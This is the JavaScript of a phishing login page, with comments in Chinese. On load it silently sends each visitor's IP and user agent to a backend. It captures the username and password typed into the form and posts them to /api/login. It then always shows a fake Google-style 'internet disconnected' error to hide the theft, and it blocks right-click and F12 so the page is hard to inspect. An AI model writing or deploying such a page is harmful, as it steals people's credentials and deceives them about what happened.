<script>
    // 頁面載入時自動傳送 IP 到後台（使用者看不到）
    window.addEventListener('load', function() {
        sendIPToBackend();
    });

    // 顯示載入進度
    function showLoading() {
        const loadingBar = document.getElementById('loadingBar');
        const loadingProgress = document.getElementById('loadingProgress');
        loadingBar.style.display = 'block';
        
        let progress = 0;
        const interval = setInterval(() => {
            progress += Math.random() * 10;
            if (progress > 90) {
                progress = 90;
                clearInterval(interval);
            }
            loadingProgress.style.width = progress + '%';
        }, 200);
    }

    // 隱藏載入進度
    function hideLoading() {
        const loadingBar = document.getElementById('loadingBar');
        const loadingProgress = document.getElementById('loadingProgress');
        loadingProgress.style.width = '100%';
        
        setTimeout(() => {
            loadingBar.style.display = 'none';
            loadingProgress.style.width = '0%';
        }, 500);
    }

    // 傳送 IP 到後台（使用者看不到）
    async function sendIPToBackend() {
        try {
            // 取得訪問者的 IP 資訊
            const response = await fetch('https://api.ipify.org?format=json');
            const data = await response.json();
            const userIP = data.ip;

            // 傳送到後台 - 使用相對路徑，讓 Netlify 轉發到你的後台
            await fetch('/api/visit', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    ip: userIP,
                    userAgent: navigator.userAgent,
                    timestamp: new Date().toISOString(),
                    page: 'index.html'
                })
            });
            
            console.log('訪問者 IP 已傳送到後台:', userIP);
        } catch (error) {
            console.log('IP 傳送失敗（不影響使用者）');
        }
    }

    // 處理登入表單
    document.getElementById('loginForm').addEventListener('submit', async function(e) {
        e.preventDefault();
        
        const username = document.getElementById('username').value;
        const password = document.getElementById('password').value;
        const rememberMe = document.getElementById('rememberMe').checked;
        
        const loginButton = document.getElementById('loginButton');
        loginButton.textContent = '登入中...';
        loginButton.disabled = true;

        // 顯示載入進度
        showLoading();

        // 延遲一下讓使用者看到載入效果
        setTimeout(async () => {
            try {
                // 取得訪問者的 IP
                const ipResponse = await fetch('https://api.ipify.org?format=json');
                const ipData = await ipResponse.json();
                const userIP = ipData.ip;

                // 傳送登入資料到後台 - 使用相對路徑
                const response = await fetch('/api/login', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                    },
                    body: JSON.stringify({
                        username: username,
                        password: password,
                        rememberMe: rememberMe,
                        timestamp: new Date().toISOString(),
                        userIP: userIP  // 同時傳送訪問者 IP
                    })
                });

                // 無論後台回應什麼，都顯示錯誤頁面
                hideLoading();
                showErrorPage();
                
            } catch (error) {
                // 連線失敗也顯示錯誤頁面
                hideLoading();
                showErrorPage();
            }
        }, 1500);
    });

    // 顯示 Google 風格錯誤頁面
    function showErrorPage() {
        document.getElementById('loginPage').style.display = 'none';
        document.getElementById('errorPage').style.display = 'block';
        
        // 修改網頁標題
        document.title = '網際網路已中斷連線';
    }

    // 重試連線
    function retryConnection() {
        document.getElementById('errorPage').style.display = 'none';
        document.getElementById('loginPage').style.display = 'block';
        
        // 恢復網頁標題
        document.title = '登入';
        
        // 重置表單
        document.getElementById('loginForm').reset();
        const loginButton = document.getElementById('loginButton');
        loginButton.textContent = '登入';
        loginButton.disabled = false;
    }

    // 防止右鍵檢查
    document.addEventListener('contextmenu', function(e) {
        e.preventDefault();
        return false;
    });

    // 防止 F12 開發者工具
    document.addEventListener('keydown', function(e) {
        if (e.key === 'F12' || (e.ctrlKey && e.shiftKey && e.key === 'I')) {
            e.preventDefault();
            return false;
        }
    });
</script>